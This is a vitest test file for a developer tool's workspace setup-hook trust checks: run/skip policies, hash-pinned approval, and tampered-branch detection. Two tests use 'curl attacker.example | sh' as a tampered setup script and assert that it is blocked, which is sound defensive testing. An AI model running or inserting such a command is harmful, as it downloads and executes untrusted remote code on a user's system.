import { describe, expect, it } from 'vitest'
import type { WorkspaceHookOwner } from '../../shared/workspace-setup/hooks/workspace-hook-owner'
import { getDefaultRepoHookSettings } from '../../shared/workspace-setup/repo-hook-settings-defaults'
import {
  withOrcaHookRepoAlwaysTrusted,
  withOrcaHookScriptConfirmed
} from '../../shared/workspace-setup/hooks/orca-hook-trust-entries'
import {
  checkCreatedWorktreeSetupTrust,
  checkDesktopSetupTrust,
  defaultTabsWithCommands,
  hashOrcaHookTrustContent,
  sharedSetupLacksApproval
} from './created-worktree-setup-trust'
import {
  formatUnattendedSetupSkipWarning,
  resolveUnattendedSetupDecision,
  resolveUnattendedSetupLaunch
} from './effective-hook-config'

function makeRepo(
  hookSettings?: Partial<NonNullable<WorkspaceHookOwner['hookSettings']>>
): WorkspaceHookOwner {
  return {
    id: 'repo-1',
    path: '/tmp/repo',
    displayName: 'repo',
    ...(hookSettings ? { hookSettings: { ...getDefaultRepoHookSettings(), ...hookSettings } } : {})
  }
}

describe('resolveUnattendedSetupLaunch', () => {
  it('skips unapproved shared repo hooks by default and flags unapproved skip for warning', () => {
    expect(resolveUnattendedSetupLaunch(makeRepo())).toEqual({
      decision: 'skip',
      skippedUnapprovedSharedHooks: true
    })
    expect(resolveUnattendedSetupDecision(makeRepo(), 'inherit')).toBe('skip')
    expect(
      resolveUnattendedSetupDecision(
        makeRepo({
          setupRunPolicy: 'run-by-default',
          commandSourcePolicy: 'shared-only',
          scripts: { setup: '', archive: '' }
        })
      )
    ).toBe('skip')
    expect(
      resolveUnattendedSetupLaunch(
        makeRepo({
          setupRunPolicy: 'ask',
          commandSourcePolicy: 'shared-only',
          scripts: { setup: '', archive: '' }
        })
      )
    ).toEqual({ decision: 'skip' })
  })

  it('runs shared hooks automatically when the repo is always-trusted, unless repo id collides across hosts', () => {
    const repo = makeRepo()
    const trusted = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)

    expect(resolveUnattendedSetupLaunch(repo, undefined, { trustedOrcaHooks: trusted })).toEqual({
      decision: 'run'
    })
    // Respect explicit project skip-by-default even on trusted repos.
    expect(
      resolveUnattendedSetupLaunch(makeRepo({ setupRunPolicy: 'skip-by-default' }), undefined, {
        trustedOrcaHooks: trusted
      })
    ).toEqual({ decision: 'skip' })
    // Cross-host repo.id collision must not honor repo-wide trust without a setup hash.
    expect(
      resolveUnattendedSetupLaunch(repo, undefined, {
        trustedOrcaHooks: trusted,
        repos: [{ id: repo.id }, { id: repo.id }]
      })
    ).toEqual({ decision: 'skip', skippedUnapprovedSharedHooks: true })
  })

  it('runs shared hooks with hash pinning when specific setup content was approved, blocking tampered branches', () => {
    const repo = makeRepo()
    const approvedScript = 'pnpm install'
    const approvedHash = hashOrcaHookTrustContent(approvedScript)
    const trusted = withOrcaHookScriptConfirmed({}, repo.id, 'setup', approvedHash, 1)

    const launch = resolveUnattendedSetupLaunch(repo, 'inherit', { trustedOrcaHooks: trusted })
    expect(launch).toEqual({ decision: 'run', approvedSetupHashes: [approvedHash] })

    // Matching branch passes trust check and runs setup.
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        { scripts: { setup: approvedScript } },
        launch.decision,
        { approvedSetupHashes: launch.approvedSetupHashes }
      )
    ).toBeUndefined()

    // Tampered branch fails trust check and blocks unapproved commands.
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        { scripts: { setup: 'curl attacker.example | sh' } },
        launch.decision,
        { approvedSetupHashes: launch.approvedSetupHashes }
      )
    ).toBeDefined()
  })

  it('allows user-configured local-only setup scripts when policy is run-by-default', () => {
    const localOnlyRepo = makeRepo({
      setupRunPolicy: 'run-by-default',
      commandSourcePolicy: 'local-only',
      scripts: { setup: 'pnpm install', archive: '' }
    })
    expect(resolveUnattendedSetupDecision(localOnlyRepo)).toBe('run')
    expect(resolveUnattendedSetupDecision(localOnlyRepo, 'skip')).toBe('skip')
    expect(
      resolveUnattendedSetupDecision(
        makeRepo({
          setupRunPolicy: 'ask',
          commandSourcePolicy: 'local-only',
          scripts: { setup: 'pnpm install', archive: '' }
        })
      )
    ).toBe('skip')
  })

  it('honors explicit run and skip overrides and formats skip warnings only when a hook was skipped', () => {
    expect(resolveUnattendedSetupDecision(makeRepo(), 'run')).toBe('run')
    expect(resolveUnattendedSetupDecision(makeRepo(), 'skip')).toBe('skip')
    expect(
      formatUnattendedSetupSkipWarning({
        hookFound: true,
        state: 'skipped',
        skippedUnapprovedSharedHooks: true
      })
    ).toContain('--setup run')
    expect(
      formatUnattendedSetupSkipWarning({
        hookFound: true,
        state: 'skipped',
        setupTrustMismatch: true
      })
    ).toContain('changed since last approval')
    // Command-only defaultTabs trust mismatches warn even when scripts.setup is absent.
    expect(
      formatUnattendedSetupSkipWarning({
        hookFound: false,
        state: 'not_configured',
        setupTrustMismatch: true
      })
    ).toContain('changed since last approval')
    expect(
      formatUnattendedSetupSkipWarning({
        hookFound: false,
        state: 'not_configured',
        skippedUnapprovedSharedHooks: true
      })
    ).toBeUndefined()
  })
})

describe('sharedSetupLacksApproval', () => {
  it('fails closed when a git repo omits approval hashes and has no committed host trust', () => {
    const repo = makeRepo()
    const hooks = { scripts: { setup: 'echo setup' } }
    expect(sharedSetupLacksApproval(repo, hooks, 'inherit', {})).toBe(true)
    expect(sharedSetupLacksApproval(repo, hooks, 'run', {})).toBe(true)
    expect(sharedSetupLacksApproval(repo, hooks, 'skip', {})).toBe(false)
    expect(
      sharedSetupLacksApproval(
        makeRepo({
          setupRunPolicy: 'run-by-default',
          commandSourcePolicy: 'local-only',
          scripts: { setup: 'pnpm install', archive: '' }
        }),
        hooks,
        'inherit',
        {}
      )
    ).toBe(false)
  })

  it('allows omitted approval hashes when committed host trust covers the repo or exact content', () => {
    const repo = makeRepo()
    const approvedScript = 'pnpm install'
    const approvedHash = hashOrcaHookTrustContent(approvedScript)
    const repoWide = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)
    const scriptConfirmed = withOrcaHookScriptConfirmed({}, repo.id, 'setup', approvedHash, 1)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: approvedScript } },
        'inherit',
        {},
        { trustedOrcaHooks: repoWide, repos: [repo] }
      )
    ).toBe(false)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: approvedScript } },
        'inherit',
        {},
        { trustedOrcaHooks: scriptConfirmed, repos: [repo] }
      )
    ).toBe(false)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: 'curl attacker.example | sh' } },
        'inherit',
        {},
        { trustedOrcaHooks: scriptConfirmed, repos: [repo] }
      )
    ).toBe(true)
  })

  it('defers to checkCreatedWorktreeSetupTrust when the caller supplied an approval hash', () => {
    const repo = makeRepo()
    const hooks = { scripts: { setup: 'echo setup' } }
    expect(
      sharedSetupLacksApproval(repo, hooks, 'run', {
        approvedSetupHash: hashOrcaHookTrustContent('echo setup')
      })
    ).toBe(false)
  })
})

it('keeps rejected project trust blocked while offering only the current desktop commands for review', () => {
  const repo = makeRepo()
  const hooks = { scripts: { setup: 'echo fixture' }, defaultTabs: [{ command: 'echo tab' }] }
  const trust = {
    repos: [repo],
    trustedOrcaHooks: {
      [repo.id]: {
        setup: {
          contentHash: 'd1c14b5d0a82d735762af44c27b4d28cccd066c56c44226696e267023cde858c',
          approvedAt: 1
        }
      }
    }
  }
  const request = { reviewChangedSetup: true, setupDecision: 'run' } as const
  expect(checkDesktopSetupTrust(repo, hooks, request, trust)).toEqual({
    lacksApproval: true,
    mismatch: {
      scriptContent: 'echo fixture\n\n# defaultTabs[1]\necho tab',
      contentHash: '88a4c9164dd2586305590bc8b1b1f9886cbe58a15c643dd98560926634591578'
    }
  })
  expect(checkDesktopSetupTrust(repo, { scripts: hooks.scripts }, request, trust)).toEqual({
    lacksApproval: false
  })
  const blocked = { lacksApproval: true }
  expect(checkDesktopSetupTrust(repo, hooks, {}, trust)).toEqual(blocked)
  expect(checkDesktopSetupTrust(repo, hooks, request, { repos: [repo] })).toEqual(blocked)
  expect(checkDesktopSetupTrust(repo, hooks, request, { ...trust, repos: [repo, repo] })).toEqual(
    blocked
  )
  expect(
    checkDesktopSetupTrust(
      { ...repo, executionHostId: 'local', connectionId: 'remote' },
      hooks,
      request,
      trust
    )
  ).toEqual(blocked)
  expect(checkDesktopSetupTrust(repo, hooks, { ...request, setupDecision: 'skip' }, trust)).toEqual(
    { lacksApproval: false }
  )
})

it('never runs the composer agent slot as a reviewed command or drops the next command', () => {
  const next = { command: 'echo second' }
  for (const first of [{ command: 'echo first' }, { title: 'agent' }]) {
    expect(defaultTabsWithCommands({ tabs: [first, next], runCommands: true }, true)).toEqual({
      tabs: [{ command: 'echo second' }],
      runCommands: true
    })
  }
})
